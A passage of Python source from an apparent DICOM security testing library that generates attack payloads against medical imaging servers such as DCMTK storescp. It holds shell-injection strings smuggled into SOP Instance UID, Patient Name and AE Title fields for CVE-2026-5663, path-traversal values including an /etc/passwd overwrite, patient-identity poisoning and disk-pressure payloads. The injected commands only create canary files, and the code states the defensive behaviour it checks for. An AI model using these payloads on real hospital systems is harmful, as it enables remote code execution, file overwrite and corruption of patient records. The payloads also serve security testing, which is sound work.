            Element(0x0008, 0x0060, 'CS', 'MR').encode(),
            Element(0x0008, 0x0070, 'LO', 'GE MEDICAL SYSTEMS').encode(),
            Element(0x0010, 0x0010, 'PN', 'Diffusion^UNVR').encode(),
            Element(0x0010, 0x0020, 'LO', 'DIFFUN01').encode(),
            Element.raw(0x00190010, b'LO', b'GEMS_ACQU_01').encode(),
            Element.raw(0x0019100C, b'UN', b'1000').encode(),
            Element.raw(0x001910BB, b'UN', b'1.0\\0.0').encode(),
            Element.raw(0x001910BC, b'UN', b'0.0\\1.0').encode(),
            Element.raw(0x001910BD, b'UN', b'0.0\\0.0').encode(),
            Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.1').encode(),
            Element(0x0020, 0x000E, 'UI', '1.2.3.4.5.2').encode(),
            Element(0x0028, 0x0002, 'US', 1).encode(),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2').encode(),
            Element(0x0028, 0x0010, 'US', 8).encode(),
            Element(0x0028, 0x0011, 'US', 8).encode(),
            Element(0x0028, 0x0100, 'US', 16).encode(),
            Element(0x0028, 0x0101, 'US', 16).encode(),
            Element(0x0028, 0x0102, 'US', 15).encode(),
            Element(0x0028, 0x0103, 'US', 0).encode(),
            Element.raw(0x00430010, b'LO', b'GEMS_PARM_01').encode(),
            Element.raw(0x00431039, b'UN', b'1000\\0\\0\\0').encode(),
            Element.raw(0x20010010, b'LO', b'Philips Imaging DD 001').encode(),
            Element.raw(0x20011003, b'UN', b'\x00\x00\xfa\x44').encode(),
            Element.raw(0x20050010, b'LO', b'Philips MR Imaging DD 001 ').encode(),
            Element.raw(0x200510B0, b'UN', b'\x00\x00\x80\x3f').encode(),
            Element.raw(0x200510B1, b'UN', b'\x00\x00\x00\x00').encode(),
            Element.raw(0x200510B2, b'UN', b'\x00\x00\x00\x00').encode(),
            Element.raw(0x7FE00010, b'UN', b'\x01\x00' * 64).encode(),
        ])
        return AttackResult(
            name='unknown_vr_pixel_and_diffusion_private_tags',
            category='logic',
            payload=payload,
            description='MR dataset encoding GE/Philips diffusion private tags '
                        'and (7FE0,0010) PixelData with Explicit VR UN',
            expected_behavior='MR diffusion and volume parsers must '
                              'handle VR UN without global flag races or OOB reads',
            metadata={
                'coverage_scope': 'un-vr-diffusion-and-pixel-conversion',
                'bug_class': 'un-vr-reinterpretation',
                'sop_class_uid': MR_IMAGE_STORAGE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
                'transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
                'encoded_transfer_syntax': EXPLICIT_VR_LITTLE_ENDIAN_UID,
            },
        )

    @staticmethod
    def cfind_response_charset_reflection() -> AttackResult:
        """Study Root C-FIND-RQ supplying multi-byte / invalid SpecificCharacterSet.

        Targets SCPs that reflect the client's ``(0008,0005) SpecificCharacterSet``
        into outgoing C-FIND response charset conversion without validating
        supported character sets.
        """
        STUDY_ROOT_FIND = '1.2.840.10008.5.1.4.1.2.2.1'
        identifier = (
            Dataset()
            / Element(0x0008, 0x0005, 'CS', 'ISO 2022 IR 87\\ISO 2022 IR 149\\BOGUS_CS')
            / Element(0x0008, 0x0052, 'CS', 'STUDY')
            / Element(0x0010, 0x0010, 'PN', '*')
            / Element(0x0010, 0x0020, 'LO', '')
            / Element(0x0020, 0x000D, 'UI', '')
        )
        assoc = raw_associate_rq('TARGET_SCP', 'MOVEDEST', STUDY_ROOT_FIND)
        pdata = _cfind_pdata_bytes(identifier, sop_class_uid=STUDY_ROOT_FIND,
                                   message_id=1, implicit_vr=True)
        release = raw_release_rq()
        steps = [assoc, pdata, release]
        return AttackResult(
            name='cfind_response_charset_reflection',
            category='logic',
            payload=b''.join(steps),
            description='Study Root C-FIND-RQ requesting multi-valued / invalid '
                        '(0008,0005) SpecificCharacterSet to probe '
                        'CFindResponseCharset=same response conversion',
            expected_behavior='SCP must validate requested SpecificCharacterSet '
                              'and fall back to UTF-8 cleanly',
            metadata={
                'coverage_scope': 'cfind-response-charset-reflection',
                'bug_class': 'attacker-controlled-output-charset',
                'steps': steps,
            },
        )

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        """Yield every logic attack payload."""
        yield cls.transfer_syntax_mismatch()
        yield cls.negotiated_transfer_syntax_mismatch()
        yield cls.sop_class_mismatch()
        yield cls.private_creator_missing()
        yield cls.uri_ssrf()
        yield cls.file_uri_injection()
        yield cls.unc_path_injection()
        yield cls.data_uri_script()
        yield cls.cross_service_cfind_on_storage_context()
        yield cls.cross_service_cmove_on_verification_context()
        yield cls.unknown_vr_pixel_and_diffusion_private_tags()
        yield cls.cfind_response_charset_reflection()


# =============================================================================
# Shared helpers for the storescp-filename injection catalogs
# (CommandInjectionAttacks / PathTraversalAttacks operate on the same small,
#  storable image object and the same ``(id, value, note)`` payload tables.)
# =============================================================================

def _injection_base_dataset() -> Dataset:
    """A small, storable image object carrying placeholder identifiers."""
    ds = Dataset()
    ds = ds / Element(0x0008, 0x0016, 'UI', SECONDARY_CAPTURE_SOP_CLASS_UID)
    ds = ds / Element(0x0008, 0x0018, 'UI', '1.2.3.4.5')      # SOP Instance UID
    ds = ds / Element(0x0008, 0x0060, 'CS', 'OT')             # Modality
    ds = ds / Element(0x0010, 0x0010, 'PN', 'Doe^John')       # Patient Name
    ds = ds / Element(0x0010, 0x0020, 'LO', '12345')          # Patient ID
    ds = ds / Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.1')    # Study Instance UID
    ds = ds / Element(0x0020, 0x000E, 'UI', '1.2.3.4.5.2')    # Series Instance UID
    return ds


def _payload_lookup(payloads, payload_id: str, kind: str) -> Tuple[str, str]:
    """Return ``(value, description)`` for ``payload_id`` from an ``(id, value,
    note)`` table, raising a ``kind``-labelled error when it is unknown."""
    for pid, value, note in payloads:
        if pid == payload_id:
            return value, note
    raise ValueError(f'unknown {kind} id: {payload_id!r}')


# =============================================================================
# Storage SCP Abuse - unauthenticated C-STORE import/storage side effects
# =============================================================================

class StorageSCPAbuseAttacks:
    """
    Attacks targeting the broader unauthenticated Storage SCP surface.

    These are not path traversal payloads. They probe what happens when any
    same-network peer can push objects into storage/import/database workflows:
    identity validation, command-vs-dataset consistency, SOP class confusion,
    disk pressure, and private-tag pressure.

    Pure payload generators - no network I/O. Deliver with C-STORE; metadata
    carries the Storage SOP Class, SOP Instance UID, and the coverage axis.
    """

    @staticmethod
    def empty_required_identity_store() -> AttackResult:
        """Store object with empty Patient Name and Patient ID."""
        ds = _injection_base_dataset()
        ds[0x00100010] = Element(0x0010, 0x0010, 'PN', '')
        ds[0x00100020] = Element(0x0010, 0x0020, 'LO', '')
        return AttackResult(
            name='storage_empty_required_identity',
            category='storage_abuse',
            payload=ds.encode(),
            description='C-STORE object with both Patient Name and Patient ID empty',
            expected_behavior='Storage SCP should reject, quarantine, or import '
                              'without creating ambiguous patient records',
            metadata={
                'coverage_scope': 'identity-validation',
                'target_fields': ['(0010,0010) Patient Name', '(0010,0020) Patient ID'],
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @staticmethod
    def duplicate_patient_identity_conflict() -> AttackResult:
        """Store object with duplicate conflicting patient identity tags."""
        ds = Dataset()
        ds._force_append(Element(0x0008, 0x0016, 'UI', SECONDARY_CAPTURE_SOP_CLASS_UID))
        ds._force_append(Element(0x0008, 0x0018, 'UI', '1.2.3.4.5.30'))
        ds._force_append(Element(0x0008, 0x0060, 'CS', 'OT'))
        ds._force_append(Element(0x0010, 0x0010, 'PN', 'Trusted^Patient'))
        ds._force_append(Element(0x0010, 0x0010, 'PN', 'Injected^Patient'))
        ds._force_append(Element(0x0010, 0x0020, 'LO', 'TRUSTED-ID'))
        ds._force_append(Element(0x0010, 0x0020, 'LO', 'INJECTED-ID'))
        ds._force_append(Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.30.1'))
        ds._force_append(Element(0x0020, 0x000E, 'UI', '1.2.3.4.5.30.2'))
        return AttackResult(
            name='storage_duplicate_patient_identity_conflict',
            category='storage_abuse',
            payload=ds.encode(),
            description='C-STORE object with duplicate conflicting patient identity tags',
            expected_behavior='Storage/import path should reject or deterministically '
                              'resolve duplicate identities without patient merge poison',
            metadata={
                'coverage_scope': 'identity-merge-poisoning',
                'target_fields': ['(0010,0010) Patient Name', '(0010,0020) Patient ID'],
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5.30',
            },
        )

    @staticmethod
    def command_dataset_sop_class_conflict() -> AttackResult:
        """Command Storage SOP class differs from dataset SOP Class UID."""
        ds = _injection_base_dataset()
        ds[0x00080016] = Element(0x0008, 0x0016, 'UI', MR_IMAGE_STORAGE_SOP_CLASS_UID)
        return AttackResult(
            name='storage_command_dataset_sop_class_conflict',
            category='storage_abuse',
            payload=ds.encode(),
            description='C-STORE command says Secondary Capture while dataset claims MR Image Storage',
            expected_behavior='Storage SCP should reject or quarantine SOP class mismatch',
            metadata={
                'coverage_scope': 'command-dataset-sop-class-mismatch',
                'command_sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'dataset_sop_class_uid': MR_IMAGE_STORAGE_SOP_CLASS_UID,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @staticmethod
    def command_dataset_instance_uid_conflict() -> AttackResult:
        """Command Affected SOP Instance UID differs from dataset SOP Instance UID."""
        ds = _injection_base_dataset()
        ds[0x00080018] = Element(0x0008, 0x0018, 'UI', '1.2.3.4.5.31')
        return AttackResult(
            name='storage_command_dataset_instance_uid_conflict',
            category='storage_abuse',
            payload=ds.encode(),
            description='C-STORE command and dataset carry different SOP Instance UIDs',
            expected_behavior='Storage SCP should reject or handle UID mismatch deterministically',
            metadata={
                'coverage_scope': 'command-dataset-instance-uid-mismatch',
                'command_sop_instance_uid': '1.2.3.4.5',
                'dataset_sop_instance_uid': '1.2.3.4.5.31',
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @staticmethod
    def bulkdata_disk_pressure(size: int = 256 * 1024) -> AttackResult:
        """Store object with a larger raw Pixel Data value for storage pressure."""
        ds = _injection_base_dataset()
        ds = ds / Element(0x0028, 0x0010, 'US', 512)
        ds = ds / Element(0x0028, 0x0011, 'US', 512)
        ds = ds / Element(0x0028, 0x0100, 'US', 8)
        ds = ds / Element(0x7FE0, 0x0010, 'OB', b'X' * size)
        return AttackResult(
            name='storage_bulkdata_disk_pressure',
            category='storage_abuse',
            payload=ds.encode(),
            description=f'C-STORE object with {size} bytes of raw Pixel Data',
            expected_behavior='Storage SCP should enforce quotas and remain available under repeated stores',
            metadata={
                'coverage_scope': 'storage-quota-disk-pressure',
                'size': size,
                'repeat_for_detection': 100,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @staticmethod
    def private_tag_pressure(count: int = 128) -> AttackResult:
        """Store object with many private tags for scanner/import pressure."""
        ds = _injection_base_dataset()
        ds = ds / Element(0x0011, 0x0010, 'LO', 'C-SCARE')
        for i in range(count):
            ds = ds / Element(0x0011, 0x1000 + i, 'LO', f'private-{i:03d}')
        return AttackResult(
            name='storage_private_tag_pressure',
            category='storage_abuse',
            # sort_tags because group 0011 sorts before the base object's
            # (0020,xxxx) elements: appended in insertion order the Data Set
            # descends, which PS3.5 §7.1 forbids and a strict importer may
            # reject before it ever feels the private-tag pressure.
            payload=ds.encode(sort_tags=True),
            description=f'C-STORE object with {count} private data elements',
            expected_behavior='Storage/import path should bound private-tag processing and metadata insertion',
            metadata={
                'coverage_scope': 'private-tag-metadata-pressure',
                'private_tag_count': count,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @staticmethod
    def cstore_no_dataset_flag_with_data() -> AttackResult:
        """C-STORE command says no dataset while data PDV is present."""
        ds = _injection_base_dataset()
        payload, steps = _cstore_sequence_bytes(
            dataset=ds.encode(implicit_vr=True), data_set_type=0x0101)
        return AttackResult(
            name='storage_cstore_no_dataset_flag_with_data',
            category='storage_abuse',
            payload=payload,
            description='C-STORE-RQ Data Set Type says no dataset but a data PDV follows',
            expected_behavior='Storage SCP should reject inconsistent C-STORE command/data state',
            metadata={
                'coverage_scope': 'cstore-command-data-set-type-mismatch',
                'steps': steps,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @staticmethod
    def cstore_dataset_flag_without_data() -> AttackResult:
        """C-STORE command says dataset present but no data PDV follows."""
        payload, steps = _cstore_sequence_bytes(dataset=None, data_set_type=0x0000)
        return AttackResult(
            name='storage_cstore_dataset_flag_without_data',
            category='storage_abuse',
            payload=payload,
            description='C-STORE-RQ Data Set Type says dataset present but no data PDV follows',
            expected_behavior='Storage SCP should not create partial files or database rows',
            metadata={
                'coverage_scope': 'cstore-missing-data-pdv',
                'steps': steps,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @staticmethod
    def cstore_invalid_priority_with_dataset() -> AttackResult:
        """C-STORE command uses an out-of-range Priority value."""
        ds = _injection_base_dataset()
        payload, steps = _cstore_sequence_bytes(
            dataset=ds.encode(implicit_vr=True), priority=0xFFFF)
        return AttackResult(
            name='storage_cstore_invalid_priority_with_dataset',
            category='storage_abuse',
            payload=payload,
            description='C-STORE-RQ uses invalid Priority value 0xFFFF with dataset',
            expected_behavior='Storage SCP should reject or ignore invalid priority safely',
            metadata={
                'coverage_scope': 'cstore-invalid-priority',
                'steps': steps,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @staticmethod
    def cstore_move_originator_spoof() -> AttackResult:
        """C-STORE command includes spoofed Move Originator fields."""
        ds = _injection_base_dataset()
        payload, steps = _cstore_sequence_bytes(
            dataset=ds.encode(implicit_vr=True), move_originator_ae_title='ATTACKER',
            move_originator_message_id=0xFFFF)
        return AttackResult(
            name='storage_cstore_move_originator_spoof',
            category='storage_abuse',
            payload=payload,
            description='Standalone C-STORE-RQ carries spoofed Move Originator fields',
            expected_behavior='Storage SCP should not trust Move Originator fields for authorization or routing',
            metadata={
                'coverage_scope': 'cstore-move-originator-spoofing',
                'steps': steps,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        """Yield every Storage SCP abuse payload."""
        yield cls.empty_required_identity_store()
        yield cls.duplicate_patient_identity_conflict()
        yield cls.command_dataset_sop_class_conflict()
        yield cls.command_dataset_instance_uid_conflict()
        yield cls.bulkdata_disk_pressure()
        yield cls.private_tag_pressure()
        yield cls.cstore_no_dataset_flag_with_data()
        yield cls.cstore_dataset_flag_without_data()
        yield cls.cstore_invalid_priority_with_dataset()
        yield cls.cstore_move_originator_spoof()


# =============================================================================
# Command Injection Attacks - shell metacharacters in storescp exec placeholders
# =============================================================================

class CommandInjectionAttacks:
    """
    Shell command injection via storescp's execution-option placeholders
    (DCMTK issue #1194, CVE-2026-5663).

    ``storescp`` substitutes attacker-controlled DICOM values into a command
    run through ``/bin/sh -c`` whenever ``--exec-on-reception`` (``-xcr``) or
    ``--exec-on-eostudy`` (``-xcs``) is configured:

        #f  <- received file name -- derived from SOP Instance UID (0008,0018)
        #p  <- received path      -- derived from Study Instance UID (0020,000D)
                                     with --sort-on-study-uid (-su), or from
                                     Patient Name (0010,0010) with
                                     --sort-on-patientname (-sp)
        #r  <- reverse-DNS name of the calling SCU's host

    DCMTK added allowlist sanitisation for the AE-title placeholders #a/#c in
    Feb 2024 (issue #1109) but not for #f/#p/#r. An unauthenticated SCU that
    embeds shell metacharacters in these fields achieves RCE on the storescp
    host; a hardened storescp must strip or reject them.

    The #r vector depends on the SCU host's reverse-DNS record, not on the
    DICOM object, so it is documented here but not emitted as a payload.

    Pure payload generators - no network I/O. Deliver with
    ``deliver.send_cstore`` so the crafted UID also reaches the C-STORE
    command set; ``metadata`` carries the matching sop_class_uid /
    sop_instance_uid.
    """

    # Benign proof-of-concept canary: creates a marker file, destroys nothing.
    _CANARY = '/tmp/c-scare-rce'
    # Compact canary so #a / #c AE-title payloads fit inside the 16-byte
    # A-ASSOCIATE-RQ Calling/Called AE Title field.
    _AE_CANARY = '/tmp/a'

    # (id, injected suffix, description) - shell metacharacters left
    # unsanitised on the #f / #p / #r placeholders.
    _SHELL_PAYLOADS = [
        ('semicolon',   '; touch ' + _CANARY + ' ;',  'command separator'),
        ('pipe',        '| touch ' + _CANARY,         'pipe to a second command'),
        ('subshell',    '$(touch ' + _CANARY + ')',   'command substitution'),
        ('backtick',    '`touch ' + _CANARY + '`',    'backtick substitution'),
        ('logical_and', '&& touch ' + _CANARY,        'conditional chaining'),
        ('newline',     '\ntouch ' + _CANARY + '\n',  'newline-injected command'),
        ('redirect',    '> ' + _CANARY,               'output redirection'),
    ]

    # (id, 16-byte-compatible AE value, description) for #a / #c placeholders
    # in DCMTK <= 3.6.8 (prior to Feb 2024 issue #1109 allowlist fix).
    _AE_SHELL_PAYLOADS = [
        ('semicolon', ';touch ' + _AE_CANARY + ';', '16-byte AE command separator'),
        ('subshell',  '$(touch ' + _AE_CANARY + ')', '16-byte AE command substitution'),
        ('backtick',  '`touch ' + _AE_CANARY + '`',  '16-byte AE backtick substitution'),
    ]

    @classmethod
    def _lookup(cls, payload_id: str) -> Tuple[str, str]:
        """Return (suffix, description) for a shell payload id."""
        return _payload_lookup(cls._SHELL_PAYLOADS, payload_id, 'shell payload')

    @classmethod
    def _lookup_ae(cls, payload_id: str) -> Tuple[str, str]:
        """Return (ae_value, description) for a 16-byte AE shell payload id."""
        return _payload_lookup(cls._AE_SHELL_PAYLOADS, payload_id, 'AE shell payload')

    @classmethod
    def sop_instance_uid_injection(cls, payload_id: str = 'semicolon') -> AttackResult:
        """Shell metacharacters in SOP Instance UID - storescp #f placeholder."""
        suffix, note = cls._lookup(payload_id)
        malicious = '1.2.3.4.5' + suffix
        ds = _injection_base_dataset()
        ds[0x00080018] = Element(0x0008, 0x0018, 'UI', malicious)
        return AttackResult(
            name=f'cmd_injection_sop_uid_{payload_id}',
            category='command_injection',
            payload=ds.encode(),
            description=f'SOP Instance UID carries a {note}',
            expected_behavior='storescp must sanitise shell metacharacters '
                              'before substituting the #f placeholder',
            metadata={
                'cve': 'CVE-2026-5663',
                'dcmtk_issue': 1194,
                'placeholder': '#f',
                'requires_option': '--exec-on-reception / --exec-on-eostudy',
                'target_field': '(0008,0018) SOP Instance UID',
                'shell_payload': suffix,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': malicious,
            },
        )

    @classmethod
    def study_instance_uid_injection(cls, payload_id: str = 'semicolon') -> AttackResult:
        """Shell metacharacters in Study Instance UID - storescp #p placeholder.

        Reached when storescp also runs with --sort-on-study-uid (-su), which
        names the per-study subdirectory after the Study Instance UID.
        """
        suffix, note = cls._lookup(payload_id)
        malicious = '1.2.3.4.5.1' + suffix
        ds = _injection_base_dataset()
        ds[0x0020000D] = Element(0x0020, 0x000D, 'UI', malicious)
        return AttackResult(
            name=f'cmd_injection_study_uid_{payload_id}',
            category='command_injection',
            payload=ds.encode(),
            description=f'Study Instance UID carries a {note}',
            expected_behavior='storescp must sanitise shell metacharacters '
                              'before substituting the #p placeholder',
            metadata={
                'cve': 'CVE-2026-5663',
                'dcmtk_issue': 1194,
                'placeholder': '#p',
                'requires_option': '--exec-on-* with --sort-on-study-uid (-su)',
                'target_field': '(0020,000D) Study Instance UID',
                'shell_payload': suffix,
                'study_instance_uid': malicious,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @classmethod
    def patient_name_injection(cls, payload_id: str = 'semicolon') -> AttackResult:
        """Shell metacharacters in Patient Name - storescp #p placeholder.

        Reached when storescp also runs with --sort-on-patientname (-sp),
        which names the per-patient subdirectory after the Patient Name.
        """
        suffix, note = cls._lookup(payload_id)
        malicious = 'Doe^John' + suffix
        ds = _injection_base_dataset()
        ds[0x00100010] = Element(0x0010, 0x0010, 'PN', malicious)
        return AttackResult(
            name=f'cmd_injection_patient_name_{payload_id}',
            category='command_injection',
            payload=ds.encode(),
            description=f'Patient Name carries a {note}',
            expected_behavior='storescp must sanitise shell metacharacters '
                              'before substituting the #p placeholder',
            metadata={
                'cve': 'CVE-2026-5663',
                'dcmtk_issue': 1194,
                'placeholder': '#p',
                'requires_option': '--exec-on-* with --sort-on-patientname (-sp)',
                'target_field': '(0010,0010) Patient Name',
                'shell_payload': suffix,
                'patient_name': malicious,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @classmethod
    def calling_ae_injection(cls, payload_id: str = 'semicolon') -> AttackResult:
        """Shell metacharacters in Calling AE Title - storescp #a placeholder.

        In DCMTK <= 3.6.8 (including 3.6.6, before Feb 2024 issue #1109),
        ``storescp`` substitutes ``callingAETitle`` into ``#a`` without
        sanitisation, and remains reachable even when ``--timenames`` (``-tn``)
        replaces the ``#f`` filename placeholder.
        """
        malicious, note = cls._lookup_ae(payload_id)
        ds = _injection_base_dataset()
        return AttackResult(
            name=f'cmd_injection_calling_ae_{payload_id}',
            category='command_injection',
            payload=ds.encode(),
            description=f'Calling AE Title (#a) carries a {note}',
            expected_behavior='storescp must sanitise shell metacharacters '
                              'in Calling AE Title before substituting #a',
            metadata={
                'cve': 'CVE-2026-5663',
                'dcmtk_issue': 1109,
                'placeholder': '#a',
                'requires_option': '--exec-on-reception / --exec-on-eostudy',
                'target_field': 'Calling AE Title',
                'calling_ae_title': malicious,
                'shell_payload': malicious,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @classmethod
    def called_ae_injection(cls, payload_id: str = 'semicolon') -> AttackResult:
        """Shell metacharacters in Called AE Title - storescp #c placeholder.

        In DCMTK <= 3.6.8 (including 3.6.6, before Feb 2024 issue #1109),
        promiscuous ``storescp`` substitutes ``calledAETitle`` into ``#c``
        without sanitisation.
        """
        malicious, note = cls._lookup_ae(payload_id)
        ds = _injection_base_dataset()
        return AttackResult(
            name=f'cmd_injection_called_ae_{payload_id}',
            category='command_injection',
            payload=ds.encode(),
            description=f'Called AE Title (#c) carries a {note}',
            expected_behavior='storescp must sanitise shell metacharacters '
                              'in Called AE Title before substituting #c',
            metadata={
                'cve': 'CVE-2026-5663',
                'dcmtk_issue': 1109,
                'placeholder': '#c',
                'requires_option': '--exec-on-reception / --exec-on-eostudy',
                'target_field': 'Called AE Title',
                'called_ae_title': malicious,
                'shell_payload': malicious,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': '1.2.3.4.5',
            },
        )

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        """Yield every command-injection attack payload."""
        # #f - the SOP Instance UID is always attacker-controlled: full sweep.
        for pid, _suffix, _note in cls._SHELL_PAYLOADS:
            yield cls.sop_instance_uid_injection(pid)
        # #p via Study Instance UID (needs --sort-on-study-uid).
        for pid in ('semicolon', 'subshell', 'backtick'):
            yield cls.study_instance_uid_injection(pid)
        # #p via Patient Name (needs --sort-on-patientname).
        for pid in ('semicolon', 'subshell', 'newline'):
            yield cls.patient_name_injection(pid)
        # #a / #c via 16-byte Calling / Called AE Title (DCMTK 3.6.6 / issue #1109).
        for pid, _val, _note in cls._AE_SHELL_PAYLOADS:
            yield cls.calling_ae_injection(pid)
        for pid, _val, _note in cls._AE_SHELL_PAYLOADS:
            yield cls.called_ae_injection(pid)


# =============================================================================
# Path Traversal Attacks - directory traversal in stored DICOM filenames
# =============================================================================

class PathTraversalAttacks:
    """
    Relative path traversal in the DICOM attributes that DCMTK tools use to
    build the names of the files they write to disk (CVE-2022-2119 /
    CVE-2022-2120, fixed in DCMTK 3.6.7).

    storescp / dcmrecv name each received object after DICOM attributes:

        received file   <- SOP Instance UID  (0008,0018)
        per-study dir   <- Study Instance UID (0020,000D)  with --sort-on-study-uid
        per-patient dir <- Patient Name      (0010,0010)  with --sort-on-patientname

    The SCU tools (movescu / getscu) write incoming C-MOVE / C-GET
    sub-operation results the same way. Before 3.6.7 these values were used
    unsanitised, so ``../`` (POSIX) or ``..\\`` (Windows) sequences let a
    peer write DICOM files outside the intended storage directory under a
    controlled name -- a write primitive that can escalate to RCE by landing
    a file in a startup / cron / web-root path.

    CVE-2022-2119 is the SCP side: deliver these with ``deliver.send_cstore``
    to a live storescp. CVE-2022-2120 is the SCU side: serve the same crafted
    dataset from ``c_scare.server.RawSCP`` to a connecting client. The
    payloads are identical -- only the delivery direction differs.

    Pure payload generators - no network I/O. ``metadata`` carries the
    matching sop_class_uid / sop_instance_uid for send_cstore.
    """

    # (id, traversal value, description) - directory-escape sequences left
    # unsanitised on the filename-deriving attributes.
    _TRAVERSAL_PAYLOADS = [
        ('posix',    '../../../../../../tmp/c-scare-traversal',
         'POSIX relative traversal'),
        ('posix_proof', '../../../../../../tmp/c-scare-traversal-proof',
         'POSIX relative traversal with an unambiguous proof canary'),
        ('etc_passwd', '../../../../../../etc/passwd',
         'POSIX relative traversal targeting /etc/passwd overwrite'),
        ('null_byte', '../../../../../../tmp/attacker-controlled.attacker\x00.DCM',
         'POSIX traversal with attacker-controlled extension before NUL truncation'),
        ('ui_pad_nul', '../../../../../../tmp/c-scare-ui-pad0',
         'odd-length UI traversal relying on DICOM NUL padding'),
        ('overlong_uid', '../../../../../../tmp/c-scare-' + ('A' * 80),
         'over-64-character UI traversal value'),
        ('vm_first', '../../../../../../tmp/c-scare-vm-first\\1.2.3.4.5',
         'VM separator with malicious first SOP Instance UID value'),
        ('vm_second', '1.2.3.4.5\\../../../../../../tmp/c-scare-vm-second',
         'VM separator with malicious second SOP Instance UID value'),
        ('windows',  '..\\..\\..\\..\\..\\..\\Windows\\Temp\\c-scare-traversal',
         'Windows relative traversal'),
        ('windows_absolute', 'C:\\Windows\\Temp\\c-scare-traversal',
         'Windows drive-absolute path escaping the storage root'),
        ('unc', '\\\\localhost\\share\\c-scare-traversal',
         'Windows UNC path escaping the storage root'),
        ('absolute', '/tmp/c-scare-traversal',
         'absolute path escaping the storage root'),
        ('mixed',    '..\\../..\\../..\\../c-scare-traversal',
         'mixed forward/back separators'),
        ('encoded',  '..%2f..%2f..%2f..%2fc-scare-traversal',
         'URL-encoded traversal sequence'),
    ]

    _MULTI_FIELD_PROOF_ROOT = '../../../../../../tmp/c-scare-traversal-proof'

    @classmethod
    def _lookup(cls, payload_id: str) -> Tuple[str, str]:
        """Return (traversal value, description) for a payload id."""
        return _payload_lookup(cls._TRAVERSAL_PAYLOADS, payload_id, 'traversal payload')

    @classmethod
    def sop_instance_uid_traversal(cls, payload_id: str = 'posix') -> AttackResult:
        """Path traversal in SOP Instance UID - drives the received file name."""
        value, note = cls._lookup(payload_id)
        ds = _injection_base_dataset()
        ds[0x00080018] = Element(0x0008, 0x0018, 'UI', value)
        return AttackResult(
            name=f'path_traversal_sop_uid_{payload_id}',
            category='path_traversal',
            payload=ds.encode(),
            description=f'SOP Instance UID carries a {note}',
            expected_behavior='storescp/SCU must sanitise path separators '
                              'before naming the received file',
            metadata={
                'cve': 'CVE-2022-2119',
                'cves': ['CVE-2022-2119', 'CVE-2022-2120'],
                'coverage_scope': 'dataset-and-command-sop-instance-uid',
                'target_field': '(0008,0018) SOP Instance UID',
                'traversal_payload': value,
                'regression_case': 'null-byte-extension-bypass'
                                   if payload_id == 'null_byte' else None,
                'dicom_ui_boundary': payload_id if payload_id in (
                    'null_byte', 'ui_pad_nul', 'overlong_uid') else None,
                'dicom_vm_boundary': payload_id if payload_id in (
                    'vm_first', 'vm_second') else None,
                'vm_separator': payload_id in ('vm_first', 'vm_second'),
                'null_byte_filename_truncation': payload_id in (
                    'null_byte', 'ui_pad_nul'),
                'overlong_uid': payload_id == 'overlong_uid',
                'attacker_controlled_extension': '.attacker'
                                                 if payload_id == 'null_byte'
                                                 else None,
                'extension_bypass': '.DCM suffix may be hidden behind embedded NUL'
                                    if payload_id in ('null_byte', 'ui_pad_nul')
                                    else None,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': value,
            },
        )

    @classmethod
    def command_sop_instance_uid_traversal(cls,
                                           payload_id: str = 'null_byte') -> AttackResult:
        """Path traversal in C-STORE command Affected SOP Instance UID only.

        Some receivers derive the stored filename from the DIMSE command set
        instead of the dataset value. This keeps the dataset SOP Instance UID
        benign while sending the malicious value as (0000,1000).
        """
        value, note = cls._lookup(payload_id)
        ds = _injection_base_dataset()
        return AttackResult(
            name=f'path_traversal_command_sop_uid_{payload_id}',
            category='path_traversal',
            payload=ds.encode(),
            description=f'C-STORE command Affected SOP Instance UID carries a {note}',
            expected_behavior='Receiver must sanitise the command SOP Instance UID '
                              'before naming the received file',
            metadata={
                'cve': 'CVE-2022-2119',
                'cves': ['CVE-2022-2119', 'CVE-2022-2120'],
                'coverage_scope': 'command-sop-instance-uid-only',
                'target_field': '(0000,1000) Affected SOP Instance UID',
                'dataset_sop_instance_uid': '1.2.3.4.5',
                'traversal_payload': value,
                'regression_case': 'null-byte-extension-bypass'
